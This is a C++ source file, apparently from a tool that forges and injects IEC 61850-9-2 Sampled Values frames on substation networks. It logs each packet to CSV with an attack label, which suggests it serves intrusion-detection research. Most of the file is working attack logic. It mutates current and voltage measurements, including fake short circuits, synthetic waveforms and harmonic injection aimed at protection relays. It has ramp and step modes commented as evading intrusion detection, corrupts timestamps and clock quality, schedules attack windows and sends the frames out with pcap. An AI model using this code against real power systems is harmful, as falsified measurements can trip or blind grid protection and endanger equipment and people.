void write_float_be(std::vector<uint8_t>& out, float value) {
    uint32_t raw = 0;
    std::memcpy(&raw, &value, sizeof(raw));
    out.push_back(static_cast<uint8_t>((raw >> 24) & 0xFF));
    out.push_back(static_cast<uint8_t>((raw >> 16) & 0xFF));
    out.push_back(static_cast<uint8_t>((raw >> 8) & 0xFF));
    out.push_back(static_cast<uint8_t>(raw & 0xFF));
}

void decode_samples(const uint8_t* data, size_t len, SvDecoded& decoded) {
    decoded.samples.clear();
    decoded.qualities.clear();
    const size_t decode_len = (std::min)(len, static_cast<size_t>(64));
    for (size_t offset = 0; offset + 8 <= decode_len; offset += 8) {
        decoded.samples.push_back(read_float_be(data + offset));
        decoded.qualities.push_back(read_u32(data + offset + 4, 4));
    }
}

bool iter_tlv(const std::vector<uint8_t>& data, size_t& offset, size_t end, uint8_t& tag, size_t& value_offset, size_t& length) {
    if (offset >= end || offset >= data.size()) return false;
    tag = data[offset++];
    if (!read_ber_length(data, offset, length)) return false;
    value_offset = offset;
    offset += length;
    return value_offset <= data.size() && value_offset + length <= data.size();
}

bool parse_sv_apdu(const std::vector<uint8_t>& data, size_t apdu_offset, size_t apdu_len, SvDecoded& decoded, bool decode_for_csv) {
    (void)decode_for_csv;
    if (apdu_offset >= data.size() || data[apdu_offset] != 0x60) return false;
    size_t offset = apdu_offset + 1;
    size_t outer_len = 0;
    if (!read_ber_length(data, offset, outer_len)) return false;
    size_t apdu_end = (std::min)(data.size(), offset + (std::min)(outer_len, apdu_len));

    while (offset < apdu_end) {
        uint8_t tag = 0;
        size_t value_offset = 0, length = 0;
        if (!iter_tlv(data, offset, apdu_end, tag, value_offset, length)) return false;
        if (tag == 0x80) {
            decoded.noASDU = static_cast<int>(read_u32(data.data() + value_offset, length));
        } else if (tag == 0xA2) {
            size_t seq_offset = value_offset;
            size_t seq_end = value_offset + length;
            while (seq_offset < seq_end) {
                uint8_t seq_tag = 0;
                size_t asdu_offset = 0, asdu_len = 0;
                if (!iter_tlv(data, seq_offset, seq_end, seq_tag, asdu_offset, asdu_len)) return false;
                if (seq_tag != 0x30) continue;
                size_t inner = asdu_offset;
                size_t inner_end = asdu_offset + asdu_len;
                while (inner < inner_end) {
                    uint8_t atag = 0;
                    size_t avalue = 0, alen = 0;
                    if (!iter_tlv(data, inner, inner_end, atag, avalue, alen)) return false;
                    const uint8_t* ptr = data.data() + avalue;
                    if (atag == 0x80) decoded.svID = std::string(reinterpret_cast<const char*>(ptr), alen);
                    else if (atag == 0x81) decoded.datSet = std::string(reinterpret_cast<const char*>(ptr), alen);
                    else if (atag == 0x82) {
                        decoded.smpCnt = static_cast<int>(read_u32(ptr, alen));
                        decoded.smpCnt_offset = avalue;
                        decoded.smpCnt_len = alen;
                    }
                    else if (atag == 0x83) decoded.confRev = static_cast<int>(read_u32(ptr, alen));
                    else if (atag == 0x84) {
                        decoded.refrTm = timestamp_float(ptr, alen);
                        decoded.refrTm_bytes.assign(ptr, ptr + alen);

                        if (alen >= 8)
                        decoded.timeQuality = ptr[7];
                    }
                    else if (atag == 0x85) {
                        decoded.smpSynch = static_cast<int>(read_u32(ptr, alen));
                        decoded.smpSynch_offset = avalue;
                        decoded.smpSynch_len = alen;
                    }
                    else if (atag == 0x86) decoded.smpRate = static_cast<int>(read_u32(ptr, alen));
                    else if (atag == 0x87) {
                        decoded.seqData_offset = avalue;
                        decoded.seqData_len = alen;
                        decode_samples(ptr, alen, decoded);
                    }
                }
            }
        }
    }
    return true;
}

bool is_sv_packet(const uint8_t* data, size_t len) {
    if (len < 14) return false;
    uint16_t ethertype = static_cast<uint16_t>((data[12] << 8) | data[13]);
    if (ethertype == VLAN_ETHERTYPE && len >= 18) ethertype = static_cast<uint16_t>((data[16] << 8) | data[17]);
    return ethertype == SV_ETHERTYPE;
}

bool parse_l2_fields(const uint8_t* pkt_data, size_t len, L2Fields& fields, bool decode_for_csv) {
    if (len < 22) return false;
    fields.frame.assign(pkt_data, pkt_data + len);
    fields.dst_mac = mac_to_string(pkt_data);
    fields.src_mac = mac_to_string(pkt_data + 6);
    fields.ethertype = read_u16(fields.frame, 12);
    fields.header_offset = 14;
    fields.has_vlan = false;
    if (fields.ethertype == VLAN_ETHERTYPE) {
        if (len < 26) return false;
        fields.has_vlan = true;
        fields.vlan_tag = read_u16(fields.frame, 14);
        fields.ethertype = read_u16(fields.frame, 16);
        fields.header_offset = 18;
    }
    if (fields.ethertype != SV_ETHERTYPE || len < fields.header_offset + 8) return false;
    fields.app_id = read_u16(fields.frame, fields.header_offset);
    fields.pdu_len = read_u16(fields.frame, fields.header_offset + 2);
    fields.reserved1 = read_u16(fields.frame, fields.header_offset + 4);
    fields.reserved2 = read_u16(fields.frame, fields.header_offset + 6);
    size_t apdu_offset = fields.header_offset + 8;
    size_t announced_apdu_len = fields.pdu_len > 8 ? static_cast<size_t>(fields.pdu_len - 8) : 0;
    size_t apdu_len = (std::min)(len - apdu_offset, announced_apdu_len);
    return parse_sv_apdu(fields.frame, apdu_offset, apdu_len, fields.apdu, decode_for_csv);
}

std::vector<uint8_t> make_timestamp_hires() {
    using namespace std::chrono;
    auto now = system_clock::now();
    auto sec = time_point_cast<seconds>(now);
    auto usec = duration_cast<microseconds>(now - sec).count();
    uint32_t secs = static_cast<uint32_t>(system_clock::to_time_t(now));
    uint32_t frac24 = static_cast<uint32_t>((static_cast<uint64_t>(usec) * 16777216ULL) / 1000000ULL);
    return {static_cast<uint8_t>((secs >> 24) & 0xFF), static_cast<uint8_t>((secs >> 16) & 0xFF),
            static_cast<uint8_t>((secs >> 8) & 0xFF), static_cast<uint8_t>(secs & 0xFF),
            static_cast<uint8_t>((frac24 >> 16) & 0xFF), static_cast<uint8_t>((frac24 >> 8) & 0xFF),
            static_cast<uint8_t>(frac24 & 0xFF), 0x0A};
}

std::vector<uint8_t> build_sv_pdu(const std::string& sv_id, const std::string& dat_set, int smp_cnt,
                                  const std::vector<float>& samples, int smp_rate, int conf_rev,
                                  int smp_synch, const std::vector<uint32_t>& qualities,
                                  const std::vector<uint8_t>& refr_tm = {}) {
    std::vector<float> sample_values = samples;
    sample_values.resize(8, 0.0f);
    std::vector<uint32_t> quality_values = qualities;
    quality_values.resize(8, 0);

    std::vector<uint8_t> seq_data;
    for (size_t i = 0; i < 8; ++i) {
        write_float_be(seq_data, sample_values[i]);
        write_u32(seq_data, quality_values[i]);
    }

    std::vector<uint8_t> asdu;
    tlv_write(asdu, 0x80, str_bytes(sv_id));
    if (!dat_set.empty() && dat_set != "N/A") tlv_write(asdu, 0x81, str_bytes(dat_set));
    tlv_write(asdu, 0x82, {static_cast<uint8_t>((smp_cnt >> 8) & 0xFF), static_cast<uint8_t>(smp_cnt & 0xFF)});
    std::vector<uint8_t> conf;
    write_u32(conf, static_cast<uint32_t>(conf_rev));
    tlv_write(asdu, 0x83, conf);
    tlv_write(asdu, 0x84, refr_tm.size() == 8 ? refr_tm : make_timestamp_hires());
    tlv_write(asdu, 0x85, {static_cast<uint8_t>(smp_synch & 0xFF)});
    tlv_write(asdu, 0x86, {static_cast<uint8_t>((smp_rate >> 8) & 0xFF), static_cast<uint8_t>(smp_rate & 0xFF)});
    tlv_write(asdu, 0x87, seq_data);

    std::vector<uint8_t> wrapped_asdu;
    tlv_write(wrapped_asdu, 0x30, asdu);
    std::vector<uint8_t> seq_asdu;
    tlv_write(seq_asdu, 0xA2, wrapped_asdu);
    std::vector<uint8_t> inner;
    tlv_write(inner, 0x80, {0x01});
    inner.insert(inner.end(), seq_asdu.begin(), seq_asdu.end());
    std::vector<uint8_t> pdu;
    tlv_write(pdu, 0x60, inner);
    return pdu;
}

std::vector<uint8_t> build_l2_frame_from_fields(const L2Fields& fields, const std::vector<float>& samples,
                                                std::optional<int> smp_cnt = std::nullopt,
                                                std::optional<std::array<uint8_t, 6>> src_mac = std::nullopt,
                                                std::optional<int> smp_synch = std::nullopt) {
    int out_smp_cnt = smp_cnt.value_or(fields.apdu.smpCnt >= 0 ? fields.apdu.smpCnt : 0) % SV_WRAP_DEFAULT;
    int conf_rev = fields.apdu.confRev >= 0 ? fields.apdu.confRev : 1;
    int rate = fields.apdu.smpRate >= 0 ? fields.apdu.smpRate : 80;
    int synch = smp_synch.value_or(fields.apdu.smpSynch >= 0 ? fields.apdu.smpSynch : 2);
    std::vector<uint8_t> apdu = build_sv_pdu(fields.apdu.svID == "N/A" ? "SV004001" : fields.apdu.svID,
                                             fields.apdu.datSet == "N/A" ? "LD1/LLN0.SVDataSet" : fields.apdu.datSet,
                                             out_smp_cnt, samples, rate, conf_rev, synch, fields.apdu.qualities,
                                             fields.apdu.refrTm_bytes);

    std::vector<uint8_t> frame;
    auto dst = mac_from_string(fields.dst_mac);
    auto src = src_mac.value_or(mac_from_string(fields.src_mac));
    frame.insert(frame.end(), dst.begin(), dst.end());
    frame.insert(frame.end(), src.begin(), src.end());
    if (fields.has_vlan) {
        write_u16(frame, VLAN_ETHERTYPE);
        write_u16(frame, fields.vlan_tag);
    }
    write_u16(frame, SV_ETHERTYPE);
    write_u16(frame, fields.app_id);
    write_u16(frame, static_cast<uint16_t>(8 + apdu.size()));
    write_u16(frame, fields.reserved1);
    write_u16(frame, fields.reserved2);
    frame.insert(frame.end(), apdu.begin(), apdu.end());
    while (frame.size() < 60) frame.push_back(0);
    return frame;
}

std::vector<uint8_t> build_synthetic_frame(const std::string& src_mac, const std::string& dst_mac, uint16_t app_id,
                                           int smp_cnt, const std::vector<float>& samples, uint16_t ethertype = SV_ETHERTYPE,
                                           const std::string& sv_id = "SV004001", const std::string& dat_set = "LD1/LLN0.SVDataSet",
                                           int smp_rate = 80) {
    L2Fields fields;
    fields.src_mac = src_mac;
    fields.dst_mac = dst_mac;
    fields.app_id = app_id;
    fields.ethertype = ethertype;
    fields.apdu.svID = sv_id;
    fields.apdu.datSet = dat_set;
    fields.apdu.smpRate = smp_rate;
    fields.apdu.confRev = 1;
    fields.apdu.smpSynch = 2;
    fields.apdu.qualities = std::vector<uint32_t>(8, 0);
    return build_l2_frame_from_fields(fields, samples, smp_cnt);
}

std::vector<float> samples_from_fields(const L2Fields& fields) {
    if (!fields.apdu.samples.empty()) return fields.apdu.samples;
    return {100.0f, 100.0f, 100.0f, 0.0f, 110000.0f, 110000.0f, 110000.0f, 0.0f};
}

// ramp_state: tracks current ramp value across calls; reset on new attack session
static float g_ramp_value = 0.0f;

std::vector<float> mutate_samples(const std::vector<float>& samples, const std::string& mode,
                                   double scale = 1.2, double current_offset = 50.0,double voltage_offset = 500.0,
                                   double freq_hz = 50.0, int smp_cnt = 0, int smp_rate = 4000,
                                   double phase_shift_rad = 0.0, double harmonic_amp_frac = 0.3) {
    std::vector<float> out = samples;
    out.resize(8, 0.0f);
    const size_t N = (std::min)(static_cast<size_t>(8), out.size());

    if (mode == "scale") {
        for (size_t i = 0; i < N; ++i) out[i] = static_cast<float>(out[i] * scale);

    } else if (mode == "offset") {
        for (size_t i = 0; i < N; ++i) {
            if (i == 3 || i == 7) // In, Vn
                continue;
            if(i < 4) // Current channels
                out[i] = static_cast<float>(out[i] + current_offset);
            else // Voltage channels
                out[i] = static_cast<float>(out[i] + voltage_offset);
        }

    } else if (mode == "zero") {
        for (size_t i = 0; i < N; ++i) out[i] = 0.0f;

    } else if (mode == "negate") {
        for (size_t i = 0; i < N; ++i) out[i] = -out[i];

    } else if (mode == "noise") {
        for (size_t i = 0; i < N; ++i) out[i] = static_cast<float>(out[i] + rand_real(-100.0, 100.0));

    } else if (mode == "force_max") {
        for (size_t i = 0; i < N; ++i) out[i] = 99999.0f;

    } else if (mode == "fault_simulation") {
        // 10x current channels to simulate a bolted short circuit
        for (size_t i = 0; i < N; ++i) {
            if (i < 4) out[i] = static_cast<float>(out[i] * 10.0);
        }

    // } else if (mode == "phase_inversion") {
    //     for (size_t i = 0; i < N; ++i) out[i] = -out[i];

    } else if (mode == "step") {
        // Sudden jump to a fixed large magnitude — evades slow ramp detectors
        float step_val = static_cast<float>(scale * 1000.0);  // scale reused as step magnitude multiplier
        for (size_t i = 0; i < N; ++i) out[i] = step_val;

    } else if (mode == "ramp") {
        // Gradually increase value each call to evade threshold-based IDS
        g_ramp_value += static_cast<float>(current_offset * 0.01);  // scale reused as ramp step size
        for (size_t i = 0; i < N; ++i) out[i] = static_cast<float>(out[i] + g_ramp_value);

    } else if (mode == "fake_sine") {
        // Replace legitimate measurements with a synthetic 50/60 Hz sine wave
        // (used when attacker wants a plausible-looking but attacker-controlled waveform)
        double angle = 2.0 * M_PI * freq_hz * smp_cnt / smp_rate;
        float i_peak = 141.4f;
        float v_peak = 155563.0f;
        float i_peaks[4] = {i_peak, i_peak, i_peak, 0.0f};
        float v_peaks[4] = {v_peak, v_peak, v_peak, 0.0f};
        double phase_offsets[4] = {0.0, -2.0943951023931953, 2.0943951023931953, 0.0};
        for (size_t i = 0; i < 4; ++i)
            out[i] = static_cast<float>(i_peaks[i] * std::sin(angle + phase_offsets[i]));
        for (size_t i = 4; i < 8; ++i)
            out[i] = static_cast<float>(v_peaks[i - 4] * std::sin(angle + phase_offsets[i - 4]));

    } else if (mode == "phase_shift") {
        double angle = 2.0 * M_PI * freq_hz * smp_cnt / smp_rate;
        for (size_t i = 0; i < 4; ++i) {   // current channels
            double base_angle = angle - (i < 3 ? i * 2.0943951 : 0.0);
            float amplitude = std::abs(out[i]);
            out[i] = static_cast<float>(amplitude * std::sin(base_angle + phase_shift_rad));
        }
        for (size_t i = 4; i < 8; ++i) {   // voltage channels
            double base_angle = angle - ((i-4) < 3 ? (i-4) * 2.0943951 : 0.0);
            float amplitude = std::abs(out[i]);
            out[i] = static_cast<float>(amplitude * std::sin(base_angle + phase_shift_rad));
        }
    } else if (mode == "harmonic_injection") {
        // Add a 3rd harmonic (150/180 Hz) at harmonic_amp_frac of the fundamental amplitude
        // Distorts current/voltage signals; targets protection relays sensitive to THD
        double angle = 2.0 * M_PI * freq_hz * smp_cnt / smp_rate;
        for (size_t i = 0; i < N; ++i) {
            double harmonic = harmonic_amp_frac * std::abs(out[i]) * std::sin(3.0 * angle);
            out[i] = static_cast<float>(out[i] + harmonic);
        }
    }
    return out;
}

// Phase swap: swap two phase channels (e.g. Ia↔Ib = indices 0,1 or Ia↔Ic = indices 0,2).
// Operates in-place on a sample vector.
void swap_phases(std::vector<float>& samples, size_t idx_a, size_t idx_b) {
    if (idx_a < samples.size() && idx_b < samples.size())
        std::swap(samples[idx_a], samples[idx_b]);
}

bool write_integer_at(std::vector<uint8_t>& frame, size_t offset, size_t len, uint32_t value) {
    if (len == 0 || offset + len > frame.size() || len > 4) return false;
    for (size_t i = 0; i < len; ++i) {
        size_t shift = 8 * (len - i - 1);
        frame[offset + i] = static_cast<uint8_t>((value >> shift) & 0xFF);
    }
    return true;
}

bool write_float_at(std::vector<uint8_t>& frame, size_t offset, float value) {
    if (offset + 4 > frame.size()) return false;
    uint32_t raw = 0;
    std::memcpy(&raw, &value, sizeof(raw));
    // IEC 61850-9-2 seqData stores samples big-endian (same as write_float_be in build_sv_pdu)
    frame[offset]     = static_cast<uint8_t>((raw >> 24) & 0xFF);
    frame[offset + 1] = static_cast<uint8_t>((raw >> 16) & 0xFF);
    frame[offset + 2] = static_cast<uint8_t>((raw >>  8) & 0xFF);
    frame[offset + 3] = static_cast<uint8_t>( raw        & 0xFF);
    return true;
}

bool patch_smp_cnt(std::vector<uint8_t>& frame, const L2Fields& fields, int smp_cnt) {
    return write_integer_at(frame, fields.apdu.smpCnt_offset, fields.apdu.smpCnt_len, static_cast<uint32_t>(smp_cnt & 0xFFFF));
}

bool patch_smp_synch(std::vector<uint8_t>& frame, const L2Fields& fields, int smp_synch) {
    return write_integer_at(frame, fields.apdu.smpSynch_offset, fields.apdu.smpSynch_len, static_cast<uint32_t>(smp_synch & 0xFF));
}

// Patch the 8-byte refrTm field (UTC-timestamp: 4-byte seconds, 3-byte 24-bit fraction, 1-byte time-quality).
// skew_ms: milliseconds to add to the timestamp (positive = future, negative = past).
// corrupt_tq: if true, sets the Clock-Failure bit (0x80) and Leap-Second-Known (0x40) in time quality byte,
//             signalling to the receiver that the grandmaster clock is unreliable.
// Returns true if the field was found and patched in-place.
bool patch_refr_tm(std::vector<uint8_t>& frame, const L2Fields& fields, int skew_ms, bool corrupt_tq) {
    // refrTm is tag 0x84, an 8-byte UTC-timestamp inside the ASDU.
    // We scan the frame from the APDU offset looking for: tag=0x84 len=0x08
    size_t search_start = fields.header_offset + 8;  // skip L2 SV header
    if (search_start + 2 >= frame.size()) return false;
    size_t pos = search_start;
    while (pos + 10 <= frame.size()) {
        if (frame[pos] == 0x84 && frame[pos + 1] == 0x08) {
            // Found the refrTm TLV value at pos+2
            size_t ts_off = pos + 2;
            if (ts_off + 8 > frame.size()) return false;
            // Read existing 32-bit seconds
            uint32_t secs = (static_cast<uint32_t>(frame[ts_off])     << 24) |
                            (static_cast<uint32_t>(frame[ts_off + 1]) << 16) |
                            (static_cast<uint32_t>(frame[ts_off + 2]) <<  8) |
                             static_cast<uint32_t>(frame[ts_off + 3]);
            // Apply whole-second part of skew
            int skew_s = skew_ms / 1000;
            int skew_ms_rem = skew_ms % 1000;  // remaining ms after whole seconds

            // double old_refrTm = fields.apdu.refrTm;
            // double new_refrTm = old_refrTm + (static_cast<double>(skew_ms) / 1000.0);

            // std::cout<< "[TIME_SYNC] refrTm "<< std::fixed << std::setprecision(6)<< old_refrTm<< " -> "<< new_refrTm<< " (skew=" << skew_ms << " ms)"<< std::endl;

            secs = static_cast<uint32_t>(static_cast<int64_t>(secs) + skew_s);
            frame[ts_off]     = static_cast<uint8_t>((secs >> 24) & 0xFF);
            frame[ts_off + 1] = static_cast<uint8_t>((secs >> 16) & 0xFF);
            frame[ts_off + 2] = static_cast<uint8_t>((secs >>  8) & 0xFF);
            frame[ts_off + 3] = static_cast<uint8_t>( secs        & 0xFF);
            // Apply sub-second skew to 24-bit fraction field (1 fraction unit = 1/2^24 s ≈ 59.6 ns)
            uint32_t frac24 = (static_cast<uint32_t>(frame[ts_off + 4]) << 16) |
                              (static_cast<uint32_t>(frame[ts_off + 5]) <<  8) |
                               static_cast<uint32_t>(frame[ts_off + 6]);
            int64_t frac_delta = (static_cast<int64_t>(skew_ms_rem) * 16777216LL) / 1000LL;
            frac24 = static_cast<uint32_t>(static_cast<int64_t>(frac24) + frac_delta);
            frame[ts_off + 4] = static_cast<uint8_t>((frac24 >> 16) & 0xFF);
            frame[ts_off + 5] = static_cast<uint8_t>((frac24 >>  8) & 0xFF);
            frame[ts_off + 6] = static_cast<uint8_t>( frac24        & 0xFF);
            // Corrupt time-quality byte: Clock Failure (bit7) + Leap-Second-Known (bit6)
            if (corrupt_tq){

                frame[ts_off + 7] |= 0xC0;
                // std::cout<< "TQ="<< std::hex<< (int)frame[ts_off + 7]<< std::dec<< std::endl;
            }    
            return true;
        }
        ++pos;
    }
    return false;  // refrTm not found (optional field)
}

bool patch_samples(std::vector<uint8_t>& frame, const L2Fields& fields, const std::vector<float>& samples) {
    // seqData_offset==0 means the parser never found tag 0x87 — frame cannot be patched in-place
    if (fields.apdu.seqData_offset == 0 || fields.apdu.seqData_len < 8) return false;
    if (fields.apdu.seqData_offset + fields.apdu.seqData_len > frame.size()) return false;
    const size_t count = (std::min)(static_cast<size_t>(8),
                          (std::min)(samples.size(), fields.apdu.seqData_len / 8));
    for (size_t i = 0; i < count; ++i) {
        // Each sample slot = 4-byte float (BE) + 4-byte quality word; stride = 8
        if (!write_float_at(frame, fields.apdu.seqData_offset + (i * 8), samples[i])) return false;
    }
    return true;
}

std::string value_or_na(int value) {
    return value >= 0 ? std::to_string(value) : "N/A";
}

std::string float_to_string(float value) {
    std::ostringstream ss;
    ss << std::fixed << std::setprecision(3) << value;
    return ss.str();
}

std::string timestamp_to_string(double value) {
    if (value < 0.0) return "N/A";
    std::ostringstream ss;
    ss << std::fixed << std::setprecision(9) << value;
    return ss.str();
}

CsvRow make_csv_row(const L2Fields& fields, const std::string& attack) {
    CsvRow row;
    row.source = fields.src_mac;
    row.destination = fields.dst_mac;
    row.type = "0x88ba";
    row.appId = std::to_string(fields.app_id);
    row.length = std::to_string(fields.pdu_len);
    row.svID = fields.apdu.svID;
    row.datSet = fields.apdu.datSet;
    row.smpCnt = value_or_na(fields.apdu.smpCnt);
    row.confRev = value_or_na(fields.apdu.confRev);
    row.refrTm = timestamp_to_string(fields.apdu.refrTm);
    row.refrTmQuality = fields.apdu.timeQuality;
    row.smpSynch = value_or_na(fields.apdu.smpSynch);
    row.smpRate = value_or_na(fields.apdu.smpRate);
    for (size_t i = 0; i < row.channels.size(); ++i)
        row.channels[i] = i < fields.apdu.samples.size() ? float_to_string(fields.apdu.samples[i]) : "N/A";
    row.attack = attack;
    return row;
}

// Overload: same as above but writes mutated_samples into the channel columns instead of
// fields.apdu.samples.  Use this for attack packets so CSV records what was actually sent.
CsvRow make_csv_row(const L2Fields& fields, const std::string& attack,
                    const std::vector<float>& mutated_samples) {
    CsvRow row = make_csv_row(fields, attack);
    for (size_t i = 0; i < row.channels.size(); ++i)
        row.channels[i] = i < mutated_samples.size() ? float_to_string(mutated_samples[i]) : "0.000";
    return row;
}

bool make_csv_row_from_packet(const uint8_t* data, size_t len, const std::string& attack, CsvRow& row) {
    L2Fields parsed;
    if (!parse_l2_fields(data, len, parsed, true)) return false;
    // std::cout
    // << "Parsed TQ="
    // << std::hex
    // << (int)parsed.apdu.timeQuality
    // << std::dec
    // << std::endl;
    row = make_csv_row(parsed, attack);
    return true;
}

struct Config {
    std::string capture_iface = R"(\Device\NPF_{7363A273-FC17-425C-B91D-51BA9B94D96D})";
    std::string forward_iface = R"(\Device\NPF_{AD0BA7B4-05F7-4054-ACA4-85A982A7A9C2})";
    std::string src_mac = "02:00:00:00:00:01";
    std::string dst_mac = "01:0c:cd:04:40:01";
    std::string sv_id = "SV004001";
    std::string dat_set = "LD1/LLN0.SVDataSet";
    int duration = 10;
    int interval_ms = 1;
    int delay_ms = 50;
    int smp_cnt = 0;
    int smp_rate = 80;
    int rollback_offset = rand_int(25, 100);
    uint16_t app_id = TARGET_SV_APP_ID;
    bool enable_csv = true;
    size_t csv_queue_size = DEFAULT_CSV_QUEUE_SIZE;
    std::string csv_path = "sv_capture.csv";
    Scenario scenario = Scenario::NONE;
    // Controllable sub-mode overrides (empty = pick randomly at runtime)
    std::string mutation_mode = "";   // scale|offset|zero|negate|noise|force_max|fault_simulation|
                                      // phase_inversion|step|ramp|fake_sine|phase_shift|
                                      // harmonic_injection|phase_swap_ab|phase_swap_ac
    std::string replay_mode   = "";   // cycle|newest|oldest|random
    std::string delay_mode    = "";   // fixed|random
    // Physical parameters
    double freq_hz         = 50.0;   // grid frequency for sine synthesis (50 or 60)
    double phase_shift_deg = 30.0;   // phase shift angle for phase_shift mutation mode
    double harmonic_frac   = 0.3;    // harmonic amplitude as fraction of fundamental (harmonic_injection)
    double dm_attack_min_sec = 0.25; // random DATA_MANIPULATION attack window minimum
    double dm_attack_max_sec = 5.0;  // random DATA_MANIPULATION attack window maximum
    double dm_attack_sec = 0.0;      // fixed DATA_MANIPULATION attack duration; <=0 means random range
    std::string svid_spoof = "";     // if non-empty, replace svID with this value in DATA_MANIPULATION

    // Wall-clock attack window timing (used by REPLAY and other scenarios)
    // Timeline: [0..attack_start_sec) = normal, then cycles of [attack, gap, attack, gap...]
    double attack_start_sec    = 5.0;   // normal warmup before first attack window
    double attack_duration_sec = 10.0;  // length of each attack window (seconds)
    double normal_gap_sec      = 5.0;   // normal gap between attack windows (seconds)

    // ── Mode-cycle settings ──────────────────────────────────────────────────
    // When mode_cycle=true the attacker walks through every sub-mode of the
    // chosen scenario sequentially instead of picking one at random.
    // Timeline inside each attack window:
    //   [mode_gap_sec NORMAL] [mode_window_sec MODE_0] [mode_gap_sec NORMAL]
    //   [mode_window_sec MODE_1] [mode_gap_sec NORMAL] ... repeat for all modes
    // The outer attack_duration_sec / normal_gap_sec scheduler still controls
    // when the attack session starts and stops; mode cycling runs inside it.
    bool   mode_cycle      = false;   // --mode-cycle : cycle all sub-modes sequentially
    double mode_window_sec = 1.0;     // --mode-window-sec : seconds per sub-mode
    double mode_gap_sec    = 0.5;     // --mode-gap-sec    : normal gap between sub-modes
};

struct AttackWindow {
    bool active = false;
    bool changed = false;
    double elapsed_sec = 0.0;
};

class AttackScheduler {
private:
    const Config& cfg_;
    std::chrono::high_resolution_clock::time_point start_;
    bool last_active_ = false;

public:
    AttackScheduler(const Config& cfg, std::chrono::high_resolution_clock::time_point start)
        : cfg_(cfg), start_(start) {}

    AttackWindow update(std::chrono::high_resolution_clock::time_point now) {
        AttackWindow state;
        state.elapsed_sec = std::chrono::duration<double>(now - start_).count();

        if (cfg_.scenario != Scenario::NONE &&
            cfg_.scenario != Scenario::EAVESDROPPING &&
            cfg_.attack_duration_sec > 0.0 &&
            state.elapsed_sec >= cfg_.attack_start_sec) {
            double gap = (std::max)(0.0, cfg_.normal_gap_sec);
            double cycle = cfg_.attack_duration_sec + gap;
            if (cycle <= cfg_.attack_duration_sec) {
                state.active = true;
            } else {
                double phase = std::fmod(state.elapsed_sec - cfg_.attack_start_sec, cycle);
                state.active = phase < cfg_.attack_duration_sec;
            }
        }

        state.changed = state.active != last_active_;
        last_active_ = state.active;
        return state;
    }
};

// ── ModeScheduler ─────────────────────────────────────────────────────────────
// Drives sequential sub-mode cycling when cfg.mode_cycle == true.
//
// Flat timeline — completely independent of AttackScheduler.  The AttackScheduler
// is bypassed entirely when mode_cycle=true; this class is the SOLE timing authority.
//
// Full session timeline:
//
//   t=0                     t=attack_start_sec
//   │<── NORMAL warmup ────>│<─── mode-cycle sequence ─────────────────────────>│
//                            GAP  MODE[0]  GAP  MODE[1]  GAP  ...  MODE[N-1]  GAP
//                            │    │        │    │         │         │           │
//                            0.5s  1.0s   0.5s  1.0s    0.5s      1.0s       0.5s
//
// After the last mode a final gap is emitted then the sequence stops (attack_active=false).
// When mode_cycle == false this class returns attack_active=false always; AttackScheduler
// controls the window instead (existing behaviour, unchanged).
//
// Scenarios with sub-modes:
//   data_manipulation / man_in_the_middle : 15 mutation modes
//   denial_of_service                     :  2 sub-modes
//   replay                                :  1 sub-modes
//   sequence_manipulation                 :  4 sub-modes
//   delay                                 :  1 sub-modes
//   all others                            :  1 synthetic "default" mode (no gap, runs until duration)

struct ModeState {
    bool        active;       // true = currently in an attack sub-mode window
    bool        in_gap;       // true = currently in the normal gap between modes
    bool        changed;      // true on the first tick of a new state
    std::string mode;         // current sub-mode name (empty when in_gap or !active)
    int         mode_index;   // 0-based index into the mode list (-1 during warmup/gap)
    bool        all_done;     // true after the last mode+gap has finished
};

class ModeScheduler {
public:
    ModeScheduler(const Config& cfg, const std::vector<std::string>& modes)
        : cfg_(cfg), modes_(modes) {}

    // Call once per captured packet.  session_elapsed = seconds since capture started.
    ModeState update(double session_elapsed) {
        ModeState s{};
        s.mode_index = -1;

        // ── mode_cycle disabled: this class is a no-op ─────────────────────
        if (!cfg_.mode_cycle) {
            s.active = false; s.in_gap = false; s.changed = false;
            s.all_done = false;
            return s;
        }

        // ── still in initial normal warmup ────────────────────────────────
        if (session_elapsed < cfg_.attack_start_sec) {
            s.active = false; s.in_gap = false;
            s.changed = (last_state_ != State::WARMUP);
            last_state_ = State::WARMUP;
            return s;
        }

        // ── into the mode-cycle region ────────────────────────────────────
        // For scenarios with no sub-modes we treat it as a single "default"
        // mode with no gaps so the attack runs continuously.
        bool no_submodes = modes_.empty();
        if (no_submodes) {
            // Single continuous attack block — no gaps, no cycling
            s.active     = true;
            s.in_gap     = false;
            s.mode       = "";       // caller uses its own cfg field
            s.mode_index = 0;
            s.changed    = (last_state_ != State::MODE);
            last_state_  = State::MODE;
            return s;
        }

        int    n      = static_cast<int>(modes_.size());
        double slot   = cfg_.mode_gap_sec + cfg_.mode_window_sec;  // one full gap+mode slot
        double t      = session_elapsed - cfg_.attack_start_sec;   // time since cycle start

        // Total sequence length: n slots + one final trailing gap
        double total  = slot * n + cfg_.mode_gap_sec;

        if (t >= total) {
            // All modes completed — stay quiet (caller labels "normal")
            s.active   = false;
            s.in_gap   = false;
            s.all_done = true;
            s.changed  = (last_state_ != State::DONE);
            last_state_ = State::DONE;
            return s;
        }

        // Position inside the repeating sequence of slots
        // Layout of one slot:  [gap_sec | mode_window_sec]
        // At t=0 we enter the first gap before mode[0].
        double pos     = t;                              // position in full sequence
        int    idx     = static_cast<int>(pos / slot);  // which slot (0-based)
        idx = (std::min)(idx, n - 1);                     // clamp in case of float rounding
        double in_slot = pos - idx * slot;              // offset within this slot

        bool in_gap = (in_slot < cfg_.mode_gap_sec);

        if (in_gap) {
            s.active     = false;
            s.in_gap     = true;
            s.mode_index = idx;   // which mode we're gapping before
            s.mode       = "";
            s.changed    = (last_state_ != State::GAP) || (last_idx_ != idx);
            last_state_  = State::GAP;
            last_idx_    = idx;
        } else {
            s.active     = true;
            s.in_gap     = false;
            s.mode_index = idx;
            s.mode       = modes_[static_cast<size_t>(idx)];
            s.changed    = (last_state_ != State::MODE) || (last_idx_ != idx);
            last_state_  = State::MODE;
            last_idx_    = idx;
        }

        return s;
    }

    const std::vector<std::string>& modes() const { return modes_; }

private:
    enum class State { WARMUP, GAP, MODE, DONE };
    const Config&            cfg_;
    std::vector<std::string> modes_;
    State  last_state_ = State::WARMUP;
    int    last_idx_   = -1;
};

bool send_frame(pcap_t* handle, const std::vector<uint8_t>& frame, CsvLogger* logger,  CsvRow& row) {
    if (pcap_sendpacket(handle, frame.data(), static_cast<int>(frame.size())) != 0) return false;
    row.forwardTime = current_timestamp_float();
    if (logger) logger->log_frame(row);
    return true;
}

